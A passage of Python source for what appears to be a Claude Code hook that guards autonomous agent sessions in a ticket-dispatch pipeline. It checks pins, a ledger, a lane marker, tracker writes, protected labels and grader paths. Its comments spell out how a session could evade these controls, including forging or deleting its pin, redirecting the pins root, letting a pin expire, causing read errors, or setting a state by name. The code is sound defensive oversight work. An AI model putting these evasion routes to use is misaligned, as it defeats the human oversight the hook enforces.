                           env=_child_env())
    except Exception:
        return False
    return r.returncode == 0 and any(
        line.split()[1:2] == ["blob"] for line in r.stdout.splitlines())


_CONFIG_CACHE = None


def _read_delivery_config():
    """(config, source) — config values from the COMMITTED copy on the default
    branch, NOT from the working tree. The working-tree copy sits inside the
    agent's worktree; reading it would let a session raise its own budgets or
    blank the state ID this hook matches on. Falls back to the working tree only
    when no candidate ref carries the file at all — the adoption PR, where
    nothing is dispatching anyway — and to the copy HEAD holds when the working
    copy has been moved aside (see _pipeline_configured). `(None, source)` means
    BROKEN."""
    global _CONFIG_CACHE
    if _CONFIG_CACHE is not None:
        return _CONFIG_CACHE
    raw, source = None, None
    for ref in _CONFIG_REFS:
        try:
            r = subprocess.run(
                ["git", "-C", PROJECT_ROOT, "show", f"{ref}:{DELIVERY_FILE}"],
                capture_output=True, text=True, timeout=5, env=_child_env(),
            )
            if r.returncode == 0 and r.stdout.strip():
                raw, source = r.stdout, f"{ref}:{DELIVERY_FILE}"
                break
        except Exception:
            continue
    if raw is None:
        try:
            with open(os.path.join(PROJECT_ROOT, DELIVERY_FILE)) as fh:
                raw, source = fh.read(), f"{DELIVERY_FILE} (working tree — adoption)"
        except Exception:
            raw = _git_in(PROJECT_ROOT, "show", f"HEAD:{DELIVERY_FILE}", timeout=5)
            source = f"HEAD:{DELIVERY_FILE} (adoption — the working copy was moved)"
            if not raw:
                _CONFIG_CACHE = (None, DELIVERY_FILE)
                return _CONFIG_CACHE
    try:
        cfg = json.loads(raw)
    except Exception:
        _CONFIG_CACHE = (None, source)
        return _CONFIG_CACHE
    # "A reader that does not recognize the value must refuse to run, not guess."
    if not isinstance(cfg, dict) or cfg.get("version") != DELIVERY_VERSION:
        _CONFIG_CACHE = (None, source)
        return _CONFIG_CACHE
    _CONFIG_CACHE = (cfg, source)
    return _CONFIG_CACHE


def _clean_id(v) -> str:
    """A resolved config ID, or "" for a blank or an unresolved bootstrap
    placeholder token. Guards compare state and label IDs, never display names —
    a rename in the tracker UI must not silently desync a guard (contract §1)."""
    if not isinstance(v, str):
        return ""
    v = v.strip()
    return "" if (not v or "{{" in v) else v


def _parse_iso_utc(s):
    if not isinstance(s, str) or not s.strip():
        return None
    try:
        d = datetime.fromisoformat(s.strip().replace("Z", "+00:00"))
    except Exception:
        return None
    return d if d.tzinfo else d.replace(tzinfo=timezone.utc)


def _pin_path(cfg) -> str:
    root = _pins_root(cfg)
    if not root:
        return ""
    key = hashlib.sha256(PROJECT_ROOT.encode("utf-8")).hexdigest()[:16]
    return os.path.join(root, key + ".json")


# ── the dispatcher's lane without a pin (B8) ─────────────────────────────────
# A dispatcher that binds by a person's delegation writes no pin, so its sessions used to
# read as "a human's ad-hoc session" and every WITHHOLDING tracker guard failed open for
# them. The lane is marked instead by a file the session cannot create or delete, one per
# OS account. The account and its home come from the account database, never from $USER
# or $HOME: the dispatcher loads a worktree's env file into the next session's
# environment (KIT-240), so either could be moved by a session. So `~` in
# `dispatch.pinsRoot` means the account database's home everywhere it is read, by
# _pins_root.
#
# WHERE THE MARKER LIVES. It is a fixed path in folders root owns all the way down,
# /etc/claude-pipeline/dispatched-lane/<account> (card CK-10). It used to sit under the
# pins root, <pinsRoot>/dispatched-lane/<account>, and that one still counts: either one
# there makes the lane. But the pins root is created by the role account, and a folder
# the role account owns is one it may rename, which takes the marker out of sight; root's
# /etc cannot be renamed by it. Removing the old marker gains nothing once the new one is
# there, which is why the two are OR'd and neither is required alone.
#
# THE MARKER'S RULES ALWAYS HOLD, AND A PIN CAN ONLY ADD TO THEM (KIT-645, G4). A
# dispatcher that writes no pin runs on this account, and the pins root is that account's
# own, which a session can write when its sandbox lets a write leave the worktree. A pin
# forged there used to switch the lane off: read as a pin, a maintenance pin opened every
# create. So with the marker the lane's rules hold whatever any pin says. Our own runner
# runs as the same account and writes a pin for each session it starts (contract section
# 28); a pin it wrote for a `ticket` session on the ticket the workspace folder is named
# after ADDS the pinned rules (grader paths, the ticket branch, the own ticket, no create)
# beside the lane's. Any other pin found there binds nothing and is ignored. A forged one
# that passed as the runner's could only add rules, never lift one. A pin the ledger
# expects and cannot find, and a pin that cannot be parsed or names another worktree, are
# broken, as with no marker: each could only have added rules, so each fails closed. A pin
# store the hook cannot read adds nothing, and the lane's rules hold as they did: no
# session can make the store unreadable past its walls, and a read error there must never
# stop the lane's own sessions (_pipeline_guards).
LANE_MARKER_DIR = "dispatched-lane"
LANE_MARKER_SYSTEM_DIR = "/etc/claude-pipeline/dispatched-lane"
_TICKET_DIR_RE = re.compile(r"^([A-Z][A-Z0-9]*)-(\d+)$")
LANE_UNCHECKED = "could not be checked, which counts as the lane"


def _account():
    try:
        import pwd
        entry = pwd.getpwuid(os.getuid())
        return entry.pw_name, entry.pw_dir
    except Exception:
        return "", ""


def _pins_root(cfg) -> str:
    """`dispatch.pinsRoot` resolved, or "" when it cannot be: not a string, blank, a `~`
    path with no home in the account database, or a path that does not resolve to an
    absolute one (a relative path, or `~name` for an account that does not exist). A
    relative path would be read from the hook's cwd, which a session moves with `cd`.
    `~` is never read from $HOME."""
    raw = (cfg.get("dispatch") or {}).get("pinsRoot") or "~/.claude/pipeline/pins"
    if not isinstance(raw, str) or not raw.strip():
        return ""
    raw = raw.strip()
    if raw == "~" or raw.startswith("~/"):
        _name, home = _account()
        return os.path.join(home, raw[2:]) if home else ""
    root = os.path.expanduser(raw)        # absolute, or `~other`: the database too
    return root if os.path.isabs(root) else ""


def _lane_marker(cfg) -> str:
    """The lane marker this session's account carries, or "" when it carries none.

    Two places count (see above): the system one, and the old one under the pins root.
    Each is looked for with lstat, so the entry counts, not what it may point at.

    COULD-NOT-CHECK IS NOT ABSENT (contract §13). Absent is only ENOENT or ENOTDIR. Any
    other error (a folder this account may not search, say), an account the database
    cannot name, or a home it cannot give counts as the lane: the guards it turns on
    are withholding ones, and reading "could not look" as "a person's session" would
    open all of them by inducing an error."""
    name, _home = _account()
    if not name:
        return "<the account database names no account for this uid: %s>" % LANE_UNCHECKED
    root = _pins_root(cfg)
    places = [os.path.join(LANE_MARKER_SYSTEM_DIR, name)]
    if root:
        places.append(os.path.join(root, LANE_MARKER_DIR, name))
    unchecked = ""
    for marker in places:
        try:
            os.lstat(marker)
        except OSError as exc:
            if exc.errno not in (errno.ENOENT, errno.ENOTDIR):
                unchecked = unchecked or "%s <%s: %s>" % (
                    marker, exc.strerror or exc, LANE_UNCHECKED)
            continue
        except Exception as exc:
            unchecked = unchecked or "%s <%s: %s>" % (marker, exc, LANE_UNCHECKED)
            continue
        return marker
    if not root:
        return unchecked or ("<the pins root does not resolve, so the marker under it %s>"
                             % LANE_UNCHECKED)
    return unchecked


def _runner_pin_for(pin, own) -> bool:
    """KIT-645 (G4): `pin` is one our own runner wrote for a `ticket` session on `own`, the
    ticket the workspace folder is named after (_worktree_ticket). Only such a pin adds its
    rules on the lane: one naming another ticket, another mode or another writer binds
    nothing there, whoever forged it."""
    if not (isinstance(pin, dict) and own):
        return False
    ticket = pin.get("ticket") if isinstance(pin.get("ticket"), dict) else {}
    return (str(pin.get("pinned_by") or "").startswith("runner:")
            and str(pin.get("session_mode") or "").strip().lower() == "ticket"
            and str(ticket.get("id") or "").strip().upper() == own)


def _worktree_ticket() -> str:
    """The ticket the dispatcher named this session's worktree after, or "". The
    dispatcher cuts a worktree at <base>/<ISSUE-ID> (one repository) or
    <base>/<ISSUE-ID>/<repo> (several), a folder no sandboxed session can rename
    (GitService.js, createGitWorktree). Any team's key: a Stage E review session runs
    in REV-12 in a repository whose own team is another, and REV-12 is its ticket.

    Read from the SESSION's root, never a subagent's cwd-widened one: on this lane every
    sibling worktree is named after a ticket, so the widened root would hand a subagent
    acting from <base>/ENG-456 that ticket as its own."""
    for path in (_SESSION_ROOT, os.path.dirname(_SESSION_ROOT)):
        m = _TICKET_DIR_RE.match(os.path.basename(path or ""))
        if m:
            return m.group(0)
    return ""


# ── a pin that is GONE is not one that never was (KIT-674) ───────────────────
# Every kit dispatcher appends a row to <pinsRoot>/ledger.jsonl for each pin it writes,
# and the hand-run dispatcher and the runner one carrying `released_at` for each pin they
# release (contract §3). The ledger sits beside the pins, outside every worktree, where a
# session can no more write than it can delete its pin. When an ABSENT pin's worktree has
# a last ledger row that is a pin row under PIN_LIFE_MAX_SECONDS old, a dispatcher bound
# this session and nothing released it: the pin was deleted or moved. That is MISSING, and
# broken. Read as "a person's session", it switched every withholding guard off for the
# very session that took the pin away. A row older than that names a pin that would have
# expired by now and reads as absent, so an old dispatch whose release was never recorded
# does not hold a worktree forever; a row whose age cannot be read still expects its pin.
# A ledger the hook cannot read is UNREADABLE, never empty (contract §13). Tamper-evident,
# not tamper-proof: a session that can delete its pin can edit the ledger too.
PIN_LIFE_MAX_SECONDS = 24 * 60 * 60    # the longest a kit dispatcher lets a pin live
PIN_LEDGER = "ledger.jsonl"
PIN_LEDGER_TAIL_BYTES = 256 * 1024     # a day's rows sit at the end; read no more than this


def _ledger_row_for_root(pins_root):
    """(row, error): the LAST ledger row naming this session root's worktree, or None when
    no row does or there is no ledger. `error` says what could not be read, else ""."""
    if not pins_root:
        return None, "the pins root does not resolve"
    path = os.path.join(pins_root, PIN_LEDGER)
    try:
        fd = os.open(path, os.O_RDONLY | os.O_NONBLOCK)   # a FIFO there never hangs us
    except OSError as exc:
        if exc.errno in (errno.ENOENT, errno.ENOTDIR):
            return None, ""
        return None, "%s (%s)" % (path, exc.strerror or exc)
    try:
        import stat
        st = os.fstat(fd)
        if not stat.S_ISREG(st.st_mode):
            return None, "%s (not a regular file)" % path
        start = max(0, st.st_size - PIN_LEDGER_TAIL_BYTES)
        os.lseek(fd, start, os.SEEK_SET)
        data, chunk = b"", b"-"
        while chunk and len(data) <= PIN_LEDGER_TAIL_BYTES:
            chunk = os.read(fd, 65536)
            data += chunk
    except OSError as exc:
        return None, "%s (%s)" % (path, exc.strerror or exc)
    finally:
        os.close(fd)
    lines = data.split(b"\n")
    if start:
        lines = lines[1:]                  # the tail cut its first line in two
    leaf = os.path.basename(PROJECT_ROOT)
    last = None
    for line in lines:
        try:
            row = json.loads(line.decode("utf-8"))
            wt = row.get("worktree")
            if isinstance(wt, str) and wt and (
                    wt == PROJECT_ROOT or (os.path.basename(wt.rstrip("/")) == leaf
                                           and os.path.realpath(wt) == PROJECT_ROOT)):
                last = row
        except Exception:
            continue                       # not a row, so it names no worktree
    return last, ""


def _pin_expected(cfg):
    """(row, error) for an ABSENT pin: the ledger row that says a pin must be here, or None
    when nothing does (see PIN_LIFE_MAX_SECONDS above)."""
    row, err = _ledger_row_for_root(_pins_root(cfg))
    if err or row is None or "released_at" in row:
        return None, err
    when = _parse_iso_utc(row.get("pinned_at"))
    if when is not None and (
            datetime.now(timezone.utc) - when).total_seconds() >= PIN_LIFE_MAX_SECONDS:
        return None, ""
    return row, ""


def _ledger_field(row, key):
    """One ledger value for a block message: printable, short, and "?" when unset."""
    v = (row or {}).get(key)
    text = v if isinstance(v, str) else "" if v is None else str(v)
    return re.sub(r"[^\x20-\x7e]", "?", text)[:80] or "?"


def _read_pin(cfg):
    """(pin, status, path). status ∈ ok | absent | missing | unreadable | expired |
    malformed | mismatch.

    **`expired` is not `absent`, and the difference is the whole point.** An absent
    pin means no dispatcher ever bound this session — a human's ad-hoc session in a
    configured repo, which must not be bricked. An EXPIRED pin means a binding was
    issued for this very worktree and has lapsed, so every guard that binding
    carried is now unverifiable. Contract §2 lists "`session_mode: ticket` with a
    missing, expired, or mismatched pin" as BROKEN, and per the fail-direction
    doctrine a write-blocking guard whose anchor is unusable fails CLOSED. (§3's
    "readers treat it as absent" is about the pin no longer being *authority* — and
    in `ticket` mode absence is itself broken, so the two agree.)

    The parsed pin IS returned for `expired`, because the caller must read the
    `session_mode` the session was dispatched with to know that. That is sound only
    because the worktree check runs FIRST: a lapsed pin we return is provably this
    session's own. A lapsed pin may never GRANT anything, but it must not silently
    WITHDRAW the constraints it was carrying either — an expiry that switched
    guards off would make waiting an escape.

    **`missing` is not `absent` either (KIT-674).** An absent pin the ledger still
    expects was deleted or moved, and the first value returned is then that ledger
    ROW, never a pin. A pin or ledger the hook could not read is `unreadable`, and the
    path names what could not be read. Both are broken, whatever the mode."""
    path = _pin_path(cfg)
    try:
        os.stat(path)
        present = os.path.isfile(path)
    except OSError as exc:
        if exc.errno not in (errno.ENOENT, errno.ENOTDIR):
            return None, "unreadable", "%s (%s)" % (path, exc.strerror or exc)
        present = False
    except Exception:
        present = False
    if not present:
        row, err = _pin_expected(cfg)
        if err:
            return None, "unreadable", err
        return (row, "missing", path) if row is not None else (None, "absent", path)
    try:
        with open(path) as fh:
            pin = json.load(fh)
    except Exception:
        return None, "malformed", path
    if not isinstance(pin, dict) or pin.get("pin_version") != PIN_VERSION:
        return None, "malformed", path
    wt = pin.get("worktree")
    try:
        if not isinstance(wt, str) or os.path.realpath(wt) != PROJECT_ROOT:
            return None, "mismatch", path
    except Exception:
        return None, "mismatch", path
    exp = _parse_iso_utc(pin.get("expires_at"))
    if exp is None:
        return None, "malformed", path
    if exp <= datetime.now(timezone.utc):
        return pin, "expired", path
    return pin, "ok", path


def _pins_root_inside_repo(cfg):
    """The resolved `dispatch.pinsRoot` when it lands inside this repo or any of its
    worktrees, else None.

    §3's entire argument is that the pin lives somewhere the session cannot write;
    §7 therefore makes a `pinsRoot` inside the repo a validator hard-fail. The hook
    re-checks it because a hook must not assume the validator ran — and because
    this is the highest-value payload of a poisoned config: redirect `pinsRoot`
    into the worktree and a session writes its own pin. Unresolvable → treated as
    inside, i.e. fail CLOSED. It checks the path the pin is READ from (_pins_root):
    `~` from the account database, never $HOME."""
    raw = (cfg.get("dispatch") or {}).get("pinsRoot") or "~/.claude/pipeline/pins"
    if not isinstance(raw, str) or not raw.strip():
        return "<unset>"
    try:
        root = _pins_root(cfg)
        if not root:
            return ("%s <not an absolute path once `~` is read from the account database "
                    "(no home there, a relative path, or no such account); set an "
                    "absolute path>" % raw.strip())
        root = os.path.realpath(root)
    except Exception:
        return str(raw)
    for other in [PROJECT_ROOT] + list(_worktree_roots()):
        try:
            other = os.path.realpath(other)
            if os.path.commonpath([root, other]) == other:
                return root
        except Exception:
            continue
    return None


def _is_delivery_edit(tool, inp) -> bool:
    """An Edit/Write aimed at `delivery.json` ITSELF. Always allowed through a
    BROKEN-config block, so a repo is never taken hostage by its own config (the
    bootstrap-order lesson, docs/LESSONS.md)."""
    return tool in ("Edit", "Write", "NotebookEdit") and _repo_rel(
        inp.get("file_path", "") or inp.get("notebook_path", "")) == DELIVERY_FILE


# ── payload walking (MCP tool_input is arbitrary JSON) ─────────────────────────
def _walk_items(obj, depth=0):
    """(key_or_None, value) for every node, so a guard can match on a FIELD NAME
    (acceptance criteria) or on a VALUE (a state UUID) wherever it is nested.

    List ELEMENTS are yielded, not merely recursed into. They used not to be, and a
    scalar inside a list reached no value-matching guard at all: `{"labels":
    ["agent:queued"]}` and `{"issueIds": ["ENG-456"]}` were invisible to
    _payload_strings, so the lifecycle-label, own-ticket and `ready`-state matches
    all missed the plural form of the very fields a tracker MCP takes as lists.
    Elements are yielded with key None, so the key-based checks (_ac_fields_present)
    are unaffected — a nested dict is still attributed to its own field names."""
    if depth > 12:
        return
    if isinstance(obj, dict):
        for k, v in obj.items():
            yield (k if isinstance(k, str) else None), v
            for pair in _walk_items(v, depth + 1):
                yield pair
    elif isinstance(obj, (list, tuple)):
        for v in obj:
            yield None, v
            for pair in _walk_items(v, depth + 1):
                yield pair


def _payload_strings(inp):
    return [v.strip() for _k, v in _walk_items(inp) if isinstance(v, str) and v.strip()]


_ANY_TICKET_RE = re.compile(r"^[A-Za-z][A-Za-z0-9]{0,9}-\d+$")


def _payload_ticket_ids(inp):
    """Ticket identifiers that are a WHOLE field value — `{"id": "ENG-123"}`, not
    "fixes ENG-123" inside a PR title. Prose mentions are reporting, not targets."""
    return {s.upper() for s in _payload_strings(inp) if _ANY_TICKET_RE.match(s)}


def _payload_has_value(inp, needle: str) -> bool:
    return bool(needle) and any(s == needle for s in _payload_strings(inp))


# ── tracker (MCP) write classification ────────────────────────────────────────
# Server-name agnostic on purpose: Claude Code names MCP servers however the user
# wired them (often an opaque id), so keying on "is this the Linear server" would
# be the weakest link. We key on the TOOL VERB plus self-identifying payload
# values (a configured state/label ID, or a `<teamKey>-<n>` identifier).
_MCP_NAME_RE = re.compile(r"^mcp__(?P<server>.+?)__(?P<tool>.+)$")
# A name is compared as its words in snake_case (_tracker_verb), so `CreateIssue` and
# `create-issue` are `create_issue` (KIT-984). These lists went stale once without a sound,
# when a tracker renamed its tools, so they are not the whole test: a name whose object is an
# issue is an issue write whatever its verb (_names_issue_write).
# Mutation vocabulary. EXTENSION POINT: add YOUR tracker MCP's mutation tools.
# Add a battery case in test_hooks.py for every entry you add.
_TRACKER_ISSUE_CREATE_TOOLS = frozenset({"create_issue", "issue_create", "add_issue"})
_TRACKER_ISSUE_WRITE_TOOLS = frozenset({
    "save_issue", "update_issue", "issue_update", "update_issue_status",
    "archive_issue", "unarchive_issue", "delete_issue",
})
# Upserts: the SAME verb creates when no target is given and updates when one is.
_TRACKER_UPSERT_TOOLS = frozenset({"save_issue"})
_TARGET_KEYS = ("id", "issueid", "issue_id", "identifier", "ticketid", "ticket_id")
_TRACKER_OTHER_WRITE_TOOLS = frozenset({
    "save_comment", "create_comment", "update_comment", "delete_comment",
    "save_document", "save_project", "save_milestone", "save_release",
    "save_release_note", "save_status_update", "delete_status_update",
    "create_issue_label", "save_issue_label", "save_project_label",
    "retire_issue_label", "restore_issue_label",
    "retire_project_label", "restore_project_label",
    "save_diff_comment", "delete_diff_comment",
    "submit_diff_review", "resolve_diff_thread", "merge_diff",
    "create_attachment", "create_attachment_from_upload",
    "prepare_attachment_upload", "delete_attachment",
})
_ISSUE_WORDS = frozenset({"issue", "issues", "ticket", "tickets"})
_ISSUE_CREATE_WORDS = frozenset("create add new open file clone copy duplicate import".split())


def _tracker_verb(tool):
    """A connected tool's name in snake_case, however its server writes it. "" for any tool
    that is not a connected one."""
    m = _MCP_NAME_RE.match(tool or "")
    return "_".join(_words(m.group("tool"))) if m else ""


def _names_issue_write(words):
    """The name's object is an issue itself: `EditIssue`, `BulkUpdateIssue`,
    `linear_create_issue`. Not what is done TO one (`add_label_to_issue`), and never a
    comment, which is the reporting channel (§4)."""
    return (words[-1] in _ISSUE_WORDS and "comment" not in words
            and words[-2:-1] not in (["to"], ["on"], ["from"], ["for"], ["in"]))


def _has_target_key(inp) -> bool:
    """Does the payload name an EXISTING issue at all? Deliberately independent of
    whether the value is a resolvable `<teamKey>-<n>` identifier: an opaque UUID is
    still a target, and an issue write whose target cannot be resolved to the pin
    must fail CLOSED as an update, not be waved through as a create."""
    for k, v in _walk_items(inp):
        if k and k.lower().replace("-", "_").replace("_", "") in (
                t.replace("_", "") for t in _TARGET_KEYS):
            if isinstance(v, str) and v.strip():
                return True
    return False


def _tracker_write_kind(tool, inp, cfg):
    """None | issue-create | issue-write | write — what kind of tracker mutation
    this tool call is, or None if it isn't one.

    An MCP tool whose verb we don't recognize is treated as a write when its
    payload carries a configured state/label ID, a protected label or a
    `<teamKey>-<n>` identifier: an unknown verb must not be a free pass, and a
    payload naming the pipeline's own IDs is self-identifying."""
    base = _tracker_verb(tool)
    words = base.split("_")
    if not base or _only_reads(words):
        return None
    if base in _TRACKER_ISSUE_CREATE_TOOLS:
        return "issue-create"
    if base in _TRACKER_ISSUE_WRITE_TOOLS:
        if base in _TRACKER_UPSERT_TOOLS and not _has_target_key(inp):
            return "issue-create"        # upsert with no target = a create
        return "issue-write"
    if base in _TRACKER_OTHER_WRITE_TOOLS:
        return "write"
    if _names_issue_write(words):
        return "issue-create" if _ISSUE_CREATE_WORDS.intersection(words) else "issue-write"
    lin = cfg.get("linear") or {}
    known = {_clean_id(v) for v in (lin.get("stateIds") or {}).values()}
    known |= {_clean_id(v) for v in ((lin.get("labels") or {}).get("ids") or {}).values()}
    known.discard("")
    if any(_payload_has_value(inp, k) for k in known) or _payload_ticket_ids(inp) \
            or _owned_label_hits(inp, cfg):
        return "write"
    return None


# `patch` is the Linear MCP's partial edit of the description (`save_issue`: replace,
# insert, append, …): the same rewrite of the acceptance criteria, done in pieces.
_AC_FIELDS = {"description", "descriptiondata", "acceptancecriteria", "body", "title",
              "patch"}


def _ac_fields_present(inp):
    hit = []
    for k, v in _walk_items(inp):
        if not k or k.lower().replace("_", "").replace("-", "") not in _AC_FIELDS:
            continue
        if (isinstance(v, str) and v.strip()) or isinstance(v, (list, dict)) and v:
            hit.append(k)
    return sorted(set(hit))


# ── protected labels (contract §6) ────────────────────────────────────────────
# The four classes that mean "a person (or the dispatcher) decided this":
# `agent:*` and `blocked:*` are DISPATCHER-owned supervision; `provenance:*` is the
# origin class, set at intake or by the safe-outputs executor (§5, §8), never by a
# session — a session minting `provenance:human` is the agent-produces-a-human's-signal
# defect this whole design is against, and `provenance:agent` is the executor's to apply,
# not the session's to request; `hooks-change` is the human's guard-change acknowledgement.
# This is the SAME set the gh/Bash protected-label guard covers — matched here on the
# tracker-MCP path too, so `mcp__linear__save_issue(labels=[...])` cannot set one where
# `gh issue edit --add-label` is already blocked. Matched on the canonical KEY as well as
# on the configured ID, because a tracker MCP may take either — and key matching still
# works when `linear.labels.ids` is blank or unresolved, the error path this guard fails
# CLOSED on. The classes are matched WHOLE, so a later `agent:*`/`blocked:*`/`provenance:*`
# label is covered by construction rather than by someone remembering to add it here.
_OWNED_LABEL_RE = re.compile(r"^(?:(?:agent|blocked|provenance):[\w][\w.-]*|hooks-change)$", re.IGNORECASE)


def _owned_label_hits(inp, cfg):
    """Dispatcher-owned lifecycle labels this payload NAMES, as canonical keys.

    Whole-field-value matching (via _payload_strings), so prose mentioning
    `agent:blocked` inside a comment body is reporting and does not match — the
    same rule _payload_ticket_ids uses. Add and remove both land here: the guard
    matches the label being named at all, not the direction. A configured ID matches
    case-insensitively, as _is_ready_id does: a UUID in capitals names the same label."""
    ids = ((cfg.get("linear") or {}).get("labels") or {}).get("ids") or {}
    by_id = {}
    if isinstance(ids, dict):
        for key, val in ids.items():
            if isinstance(key, str) and _OWNED_LABEL_RE.match(key.strip()):
                cid = _clean_id(val).lower()
                if cid:
                    by_id[cid] = key.strip()
    hits = set()
    for s in _payload_strings(inp):
        if _OWNED_LABEL_RE.match(s):
            hits.add(s.lower())
        elif s.lower() in by_id:
            hits.add(by_id[s.lower()].lower())
    return sorted(hits)


# ── risk / grader paths ───────────────────────────────────────────────────────
# `.claude/hooks/**` and `.claude/settings*.json` are blocked UNCONDITIONALLY by
# self-protection above, pipeline or not — nothing here makes that mode-scoped.
# These are the ADDITIONAL paths a PINNED agent session may not touch.
#
# STAGING MIRRORS ARE ON THE FLOOR TOO (KIT-14). A guard that attaches when a
# file becomes *visible* rather than when its contents are *decided* is not a
# guard. `templates/` holds the inert copies that BECOME the guarded paths at
# bootstrap — templates/README.md is the activation table — so the staged bytes
# of a pipeline workflow are the exact bytes that later run in CI holding
# repository secrets, and the activation is a bare `git mv` that reads in review
# as "just a move". The rule, stated so a future mirror is covered by it rather
# than needing its own patch: FOR EVERY FLOORED PATH, ITS STAGING COPY IS
# FLOORED WITH IT. Two mirrors exist today, and both are here.
GRADER_PATH_FLOOR = (
    ".github/workflows/**",
    "templates/workflows/**",  # → .github/workflows/** at bootstrap
    "templates/hooks/**",      # → .claude/hooks/**, which is self-protected
    DELIVERY_FILE,
)


def _grader_globs(cfg):
    globs = list(GRADER_PATH_FLOOR)
    for g in ((cfg.get("autonomy") or {}).get("riskPaths") or []):
        if isinstance(g, str) and g.strip() and g.strip() not in globs:
            globs.append(g.strip())
    return globs


def _glob_to_re(pat: str) -> str:
    """git-style glob → regex over a '/'-separated repo-relative path."""
    out, i = [], 0
    while i < len(pat):
        if pat.startswith("**/", i):
            out.append(r"(?:[^/]+/)*"); i += 3
        elif pat.startswith("**", i):
            out.append(r".*"); i += 2
        elif pat[i] == "*":
            out.append(r"[^/]*"); i += 1
        elif pat[i] == "?":
            out.append(r"[^/]"); i += 1
        else:
            out.append(re.escape(pat[i])); i += 1
    return "".join(out)


def _matches_any_glob(rel: str, globs) -> bool:
    return any(re.match("^" + _glob_to_re(g) + "$", rel) for g in globs)


def _repo_rel(path: str):
    """Repo-relative POSIX path, or None when the target is outside this worktree
    (the cross-worktree guard above owns that case)."""
    if not path:
        return None
    try:
        ap = os.path.realpath(path)
        if os.path.commonpath([ap, PROJECT_ROOT]) != PROJECT_ROOT:
            return None
        return os.path.relpath(ap, PROJECT_ROOT).replace(os.sep, "/")
    except Exception:
        return None


_BASH_SEG = r"[^\s'\"|&;<>/\\]*"


def _glob_to_bash_re(pat: str) -> str:
    """The Bash-scanning twin of _glob_to_re: matches the same path shape as a
    shell TOKEN (either separator, arbitrary directory prefix). A leading `**/`
    becomes one-or-more segments, so an extension-only glob like `**/*.key`
    cannot match a bare `'.key'` in a jq filter — bare secret files are already
    covered unconditionally by the secret-path guard above. The trailing lookahead
    is the complement of the token class, so a match must END a shell token:
    without it, an extension glob matched INSIDE a longer name (`src/api.keys`)."""
    out, i = [], 0
    while i < len(pat):
        if pat.startswith("**/", i):
            out.append(r"(?:" + _BASH_SEG + r"[/\\])+"); i += 3
        elif pat.startswith("**", i):
            out.append(r"[^\s'\"|&;<>]*"); i += 2
        elif pat[i] == "*":
            out.append(_BASH_SEG); i += 1
        elif pat[i] == "?":
            out.append(r"[^\s'\"|&;<>/\\]"); i += 1
        elif pat[i] == "/":
            out.append(r"[/\\]"); i += 1
        else:
            out.append(re.escape(pat[i])); i += 1
    return (r"(?<![\w.$~/\\-])(?:[^\s'\"|&;<>]*[/\\])?" + "".join(out)
            + r"(?=[\s'\"|&;<>]|$)")


def _grader_mutate_re(globs):
    """The SAME operator scaffold self-protection uses, aimed at the grader set —
    adding a path means adding it in two places (this Bash regex and the
    Edit/Write glob set), which is why the battery carries a case for each."""
    return _mutate_re("(?:" + "|".join(_glob_to_bash_re(g) for g in globs) + ")")


def _branch_ticket(branch: str):
    """The ticket segment of a branch name, or None. Lower-case by construction —
    BRANCH_NAME_RE is `[a-z0-9-]` only, so tracker IDs MUST be lower-cased in a
    branch and every comparison against a pinned ID is case-INsensitive."""
    m = BRANCH_NAME_RE.match(branch or "")
    return m.group("ticket") if m else None


# ── the guards themselves ─────────────────────────────────────────────────────
def _approval_guard():
    r"""State-transition / self-approval — an UNCONDITIONAL block.

    This guard used to carry a narrow in-session allow-path (epic provenance +
    complete definition of ready + no risk-path change). It is gone, and the
    reasoning is worth keeping so nobody re-derives it from §5's table:

    * **Three contract sections say it must not exist.** §2's `self-approval` row
      ("the session does not move a ticket `raw` → `ready`; only `epic/*`
      provenance auto-approves, and only *out of session*"), §5, and §8 ("`raw`,
      `ready` and `done` are never valid targets ... refused even when a caller
      passes them in `allowed_to_states` — a belt the caller cannot unbuckle"). A
      hook that permits what the validator beside it refuses is not defense in
      depth, it is a disagreement, and the permissive half is the one that decides.
    * **It could not check the rule it implemented.** §5 rule 2 requires the
      referenced epic to exist and itself be in a human-approved state. A PreToolUse
      hook holds no tracker credential and cannot read the epic, so the allow-path
      matched `^epic/\S+$` against a string and called that verification.
    * **It was only ever reachable where the architecture had already failed.**
      Under §8 a session holds no tracker credential at all — transitions travel as
      write-requests a separate job executes. So the allow-path could only fire for
      a session holding a *direct* tracker credential: precisely the deployment
      where a guard should be at its most conservative, not its most permissive.

    The approve tier still exists. It runs out of session in
    scripts/check_auto_approve.py, which can read the epic and re-derive every gate
    from sources the session cannot write (§11) — which is why
    `autonomy.autoApproveProvenance` stays `["epic"]` by default and why this hook
    no longer reads that field at all."""
    block(READY_HELP)


# ── a supervised session sets a state by ID ───────────────────────────────────
# The approval guard knows `ready` by its ID, and the Linear MCP's `save_issue` takes
# `state` as a "type, name, or ID": `state: "Ready"` (or the type `unstarted`) moved a
# ticket into `ready` past it. Nothing the kit tells a session to do sets a state by
# name: /work and /ship move the own ticket through a safe-outputs `ticket-state`
# request naming a canonical key (§8), and /plan-epic files with `linear.stateIds.raw`.
# So in a pinned session or on the dispatcher's lane, a tracker write that sets a state
# by anything but an ID is refused. Keys are compared lower-cased with `_` and `-`
# removed. Writes whose verb is not an issue's (a project's `state` is its status) are
# not asked.
_STATE_KEYS = frozenset({"state", "stateid", "statename", "statetype", "status",
                         "statusid", "statusname", "statustype", "workflowstate",
                         "workflowstateid"})
_UUID_RE = re.compile(r"^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}$",
                      re.IGNORECASE)


def _is_ready_id(value, ready) -> bool:
    """`value` is the configured `ready` state ID. Case-insensitively: a UUID in capitals
    names the same state to the tracker, so an exact match let one through."""
    return bool(ready) and isinstance(value, str) and value.strip().lower() == ready.lower()


def _states_not_by_id(inp, cfg):
    """The state values this write sets by anything but an ID, as "`key: value`" strings.
    An ID is a configured `linear.stateIds` value or a UUID, by itself or as the one thing
    in an object (`state: {id: …}`, the shape Linear's current tools take). A name, a state
    type or any other object is one the guard cannot tell apart from `ready`. A null or
    blank value sets no state."""
    ids = {_clean_id(v).lower()
           for v in (((cfg.get("linear") or {}).get("stateIds") or {}).values())}
    ids.discard("")
    named = []
    for k, v in _walk_items(inp):
        if not k or k.lower().replace("_", "").replace("-", "") not in _STATE_KEYS:
            continue
        one = v["id"] if isinstance(v, dict) and list(v) == ["id"] else v
        if one is None or (isinstance(one, str) and (
                not one.strip() or one.strip().lower() in ids or _UUID_RE.match(one.strip()))):
            continue
        named.append("`%s: %s`" % (k, json.dumps(v)[:60]))
    return named


# A parent, by every key a tracker MCP spells it with (KIT-566). Matched on the field name,
